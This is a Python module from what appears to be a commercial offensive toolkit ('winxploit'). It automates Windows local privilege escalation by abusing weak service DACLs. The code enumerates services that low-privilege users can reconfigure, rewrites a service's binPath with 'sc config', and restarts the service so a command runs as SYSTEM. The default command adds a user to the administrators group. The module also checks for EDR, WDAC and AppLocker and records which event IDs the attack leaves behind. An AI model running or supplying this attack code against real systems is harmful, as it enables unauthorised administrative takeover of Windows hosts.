"""
winxploit.modules.escalation.service.dacl_abuse - Service DACL Abuse
====================================================================

Exploits weak service DACLs that grant low-privilege users
SERVICE_CHANGE_CONFIG, SERVICE_START, or SERVICE_STOP rights.  When a
service DACL allows the current user to reconfigure a service, the module
modifies the service's ``binPath`` to execute an arbitrary command, then
restarts the service so the command runs under the service account
(typically ``NT AUTHORITY\\SYSTEM``).

MITRE ATT&CK: T1543.003 (Create or Modify System Process: Windows Service)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_applocker_status,
    check_edr_presence,
    check_wdac_status,
)
from winxploit.utils.locale import parse_sc_query, sanitize_command_arg

logger = logging.getLogger(__name__)


class ServiceDACLAbuse(BaseModule):
    """Abuse weak service DACLs to reconfigure and restart a Windows service
    with an attacker-controlled binary path.

    The attack flow:
    1. Enumerate services whose SDDL grants SERVICE_CHANGE_CONFIG (DC),
       WRITE_DAC (WD), WRITE_OWNER (WO), or GENERIC_ALL (GA) to the
       current user or well-known low-privilege groups.
    2. Save the original ``binPath`` for later cleanup.
    3. Reconfigure the service via ``sc config <svc> binPath= "<cmd>"``.
    4. Restart the service (``sc stop`` / ``sc start``).
    5. Cleanup restores the original ``binPath``.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/service/dacl_abuse"
    description = (
        "Abuse weak service DACLs to reconfigure a service's binary path "
        "and execute arbitrary commands as SYSTEM"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1543/003/",
        "https://docs.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#services",
    ]
    mitre_attack = ["T1543.003"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Service configuration change (EventID 7040)",
        "Service stop/start (EventID 7036)",
        "Process creation (sc.exe)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state (populated during run) ------------------------------

    _original_binpath: str = ""
    _target_service: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Target service name (leave empty with AUTO_SELECT=true)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute as the service binary path",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c net localgroup administrators <user> /add",
        )
        self.register_option(
            name="AUTO_SELECT",
            description="Automatically discover and select a vulnerable service",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: find services with weak DACLs."""
        try:
            current_sid = await self._get_current_user_sid(session)
            service_name = self.get_option("SERVICE_NAME")

            if service_name:
                result = await self._check_single_service(
                    session, service_name, current_sid
                )
                if result:
                    return CheckResult.likely_vulnerable(
                        confidence=0.95,
                        details=(
                            f"Service '{service_name}' has a weak DACL: "
                            f"{', '.join(result)}"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details=f"Service '{service_name}' DACL is not exploitable"
                )

            # Auto-discover vulnerable services
            vulnerable = await self._find_vulnerable_services(session, current_sid)
            if vulnerable:
                svc_names = [v["service_name"] for v in vulnerable[:5]]
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        f"Found {len(vulnerable)} service(s) with weak DACLs: "
                        f"{', '.join(svc_names)}"
                    ),
                )
            return CheckResult.not_vulnerable(
                details="No services with exploitable DACLs found"
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the service DACL abuse attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            current_sid = await self._get_current_user_sid(session)
            service_name = self.get_option("SERVICE_NAME")
            raw_command = self.get_option("COMMAND")
            auto_select = self.get_option("AUTO_SELECT")

            # Sanitize command to prevent injection
            try:
                command = sanitize_command_arg(raw_command)
            except ValueError as ve:
                return ModuleResult.failure(
                    error=f"COMMAND option contains unsafe content: {ve}"
                )

            # -- Resolve target service -----------------------------------------
            if not service_name and auto_select:
                output_lines.append("[*] Auto-selecting vulnerable service...")
                vulnerable = await self._find_vulnerable_services(
                    session, current_sid
                )
                if not vulnerable:
                    return ModuleResult.failure(
                        error="No services with exploitable DACLs found",
                        output="\n".join(output_lines),
                    )
                service_name = vulnerable[0]["service_name"]
                output_lines.append(
                    f"[+] Selected service: {service_name} "
                    f"({', '.join(vulnerable[0]['access'])})"
                )

            if not service_name:
                return ModuleResult.failure(
                    error="No SERVICE_NAME specified and AUTO_SELECT is disabled"
                )

            self._target_service = service_name

            # -- Verify the service is exploitable ------------------------------
            access_rights = await self._check_single_service(
                session, service_name, current_sid
            )
            if not access_rights:
                return ModuleResult.failure(
                    error=(
                        f"Service '{service_name}' does not have an exploitable DACL "
                        "for the current user"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Service '{service_name}' is vulnerable: "
                f"{', '.join(access_rights)}"
            )

            # -- Save original binary path --------------------------------------
            original_binpath = await self._get_service_binpath(session, service_name)
            if not original_binpath:
                return ModuleResult.failure(
                    error=f"Could not retrieve current binPath for '{service_name}'",
                    output="\n".join(output_lines),
                )

            self._original_binpath = original_binpath
            output_lines.append(f"[*] Original binPath: {original_binpath}")

            # -- Reconfigure the service ----------------------------------------
            output_lines.append(f"[*] Setting binPath to: {command}")
            config_cmd = f'sc config "{service_name}" binPath= "{command}"'
            result = await self._exec(session, config_cmd)
            if result[2] != 0:
                return ModuleResult.failure(
                    error=(
                        f"Failed to reconfigure service: "
                        f"{result[1] or result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Service binPath reconfigured successfully")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=service_name,
                    action=ArtifactAction.MODIFIED,
                    cleanup_command=(
                        f'sc config "{service_name}" binPath= '
                        f'"{original_binpath}"'
                    ),
                    description=(
                        f"Service '{service_name}' binPath changed from "
                        f"'{original_binpath}' to '{command}'"
                    ),
                )
            )

            # -- Restart the service --------------------------------------------
            output_lines.append(f"[*] Stopping service '{service_name}'...")
            stop_result = await self._exec(
                session, f'sc stop "{service_name}"'
            )
            if stop_result[2] != 0:
                # Service may already be stopped or stopping may need time
                output_lines.append(
                    f"[!] Stop returned code {stop_result[2]}: "
                    f"{stop_result[0].strip()}"
                )

            # Brief wait for the service to fully stop
            await self._exec(session, "ping -n 3 127.0.0.1 >nul 2>&1")

            output_lines.append(f"[*] Starting service '{service_name}'...")
            start_result = await self._exec(
                session, f'sc start "{service_name}"'
            )
            if start_result[2] != 0:
                # The service will likely error out after running our command,
                # which is expected behavior for payload execution
                output_lines.append(
                    f"[!] Start returned code {start_result[2]} "
                    "(expected for payload execution)"
                )
                output_lines.append(f"    {start_result[0].strip()}")
            else:
                output_lines.append("[+] Service started successfully")

            output_lines.append("[+] Payload should have executed as the service account")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Service DACL abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "service_name": self._target_service,
                "original_binpath": self._original_binpath,
                "command": command,
                "access_rights": access_rights,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1543.003"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the original service binary path."""
        if not self._target_service or not self._original_binpath:
            return False

        try:
            cmd = (
                f'sc config "{self._target_service}" binPath= '
                f'"{self._original_binpath}"'
            )
            result = await self._exec(session, cmd)
            return result[2] == 0
        except Exception:
            return False

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR, WDAC, and AppLocker before exploitation."""
        warnings: list[str] = []

        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)} — "
                    "service reconfiguration and process spawning may "
                    "trigger alerts"
                )
        except Exception as exc:
            logger.debug("EDR pre-flight check failed: %s", exc)

        try:
            wdac_enforced = await check_wdac_status(session)
            if wdac_enforced:
                warnings.append(
                    "WDAC is enforcing — commands executed via modified "
                    "binPath may be blocked if they launch unsigned binaries"
                )
        except Exception as exc:
            logger.debug("WDAC pre-flight check failed: %s", exc)

        try:
            applocker_enabled, applocker_rules = await check_applocker_status(
                session
            )
            if applocker_enabled:
                exe_rules = applocker_rules.get("Exe", 0)
                warnings.append(
                    f"AppLocker is enforcing ({exe_rules} Exe rules) — "
                    "service binPath commands may be blocked by policy"
                )
        except Exception as exc:
            logger.debug("AppLocker pre-flight check failed: %s", exc)

        return warnings

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _get_current_user_sid(self, session: Any) -> str:
        """Retrieve the SID of the current user via ``whoami /user``."""
        stdout, _, _ = await self._exec(session, "whoami /user")
        if stdout:
            match = re.search(r"(S-1-[\d-]+)", stdout)
            if match:
                return match.group(1)
        return ""

    async def _get_service_binpath(self, session: Any, service_name: str) -> str:
        """Query the current binary path of a service via ``sc qc``.

        Uses locale-aware matching for the BINARY_PATH_NAME field, which
        varies across Windows display languages.
        """
        stdout, _, rc = await self._exec(session, f'sc qc "{service_name}"')
        if rc != 0 or not stdout:
            return ""

        # Locale-aware binary path field keywords (uppercase for comparison).
        _BINPATH_KEYWORDS = (
            "BINARY_PATH_NAME",   # English
            "BINÄR_PFADNAME",     # German
            "NOM_CHEMIN_BINAIRE", # French
            "NOMBRE_RUTA_BINARIO",# Spanish
            "BINARY",             # Fallback partial match
        )

        for line in stdout.splitlines():
            stripped = line.strip()
            if not stripped or ":" not in stripped:
                continue
            field_name = stripped.split(":", 1)[0].strip().upper()
            if any(kw in field_name for kw in _BINPATH_KEYWORDS):
                return stripped.split(":", 1)[1].strip()
        return ""

    async def _find_vulnerable_services(
        self, session: Any, current_sid: str
    ) -> list[dict[str, Any]]:
        """Enumerate all services and return those with weak DACLs.

        Uses :func:`parse_sc_query` for locale-aware service name extraction.

        Returns a list of dicts with ``service_name`` and ``access`` keys.
        """
        vulnerable: list[dict[str, Any]] = []

        # Get list of service names
        stdout, _, rc = await self._exec(
            session, "sc query type= service state= all"
        )
        if rc != 0 or not stdout:
            return vulnerable

        services = parse_sc_query(stdout)
        service_names = [svc.name for svc in services if svc.name]

        for svc_name in service_names:
            access = await self._check_single_service(
                session, svc_name, current_sid
            )
            if access:
                vulnerable.append({
                    "service_name": svc_name,
                    "access": access,
                })

        return vulnerable

    async def _check_single_service(
        self, session: Any, service_name: str, current_sid: str
    ) -> list[str]:
        """Check a single service DACL and return granted dangerous rights.

        Returns an empty list if the service is not exploitable.
        """
        stdout, _, rc = await self._exec(
            session, f'sc sdshow "{service_name}"'
        )
        if rc != 0 or not stdout:
            return []

        sddl = stdout.strip()
        return self._parse_sddl_for_dangerous_access(sddl, current_sid)

    @staticmethod
    def _parse_sddl_for_dangerous_access(
        sddl: str, current_user_sid: str
    ) -> list[str]:
        """Parse an SDDL security descriptor and return a list of dangerous
        permission names if any are granted to low-privilege principals.

        Dangerous rights for service abuse:
        - DC: SERVICE_CHANGE_CONFIG (allows binPath change)
        - WD: WRITE_DAC (allows rewriting the security descriptor)
        - WO: WRITE_OWNER (allows taking ownership)
        - GA: GENERIC_ALL (full control)
        - RP + WP: SERVICE_START + SERVICE_STOP
        """
        if not sddl:
            return []

        dacl_match = re.search(r"D:[^\(]*((?:\([^)]+\))+)", sddl)
        if not dacl_match:
            return []

        dacl_str = dacl_match.group(1)
        findings: list[str] = []

        # Well-known low-privilege SIDs
        interesting_sids = {
            "BU": "BUILTIN\\Users",
            "WD": "Everyone",
            "AU": "Authenticated Users",
            "IU": "Interactive Users",
            "SU": "Service Users",
            "AN": "Anonymous",
        }

        ace_pattern = re.compile(r"\(([^)]+)\)")
        for ace_match in ace_pattern.finditer(dacl_str):
            ace_parts = ace_match.group(1).split(";")
            if len(ace_parts) < 6:
                continue

            ace_type = ace_parts[0].strip()
            rights = ace_parts[2].strip()
            sid = ace_parts[5].strip()

            # Only Allow ACEs
            if ace_type != "A":
                continue

            # Determine if this is an interesting principal
            principal_name = ""
            if sid in interesting_sids:
                principal_name = interesting_sids[sid]
            elif current_user_sid and sid == current_user_sid:
                principal_name = f"Current User ({current_user_sid})"
            else:
                continue

            dangerous_rights: list[str] = []
            if "GA" in rights:
                dangerous_rights.append("GENERIC_ALL")
            if "DC" in rights:
                dangerous_rights.append("SERVICE_CHANGE_CONFIG")
            if "WD" in rights:
                dangerous_rights.append("WRITE_DAC")
            if "WO" in rights:
                dangerous_rights.append("WRITE_OWNER")
            if "RP" in rights and "WP" in rights:
                dangerous_rights.append("SERVICE_START+STOP")

            if dangerous_rights:
                for right in dangerous_rights:
                    findings.append(f"{principal_name}: {right}")

        return findings
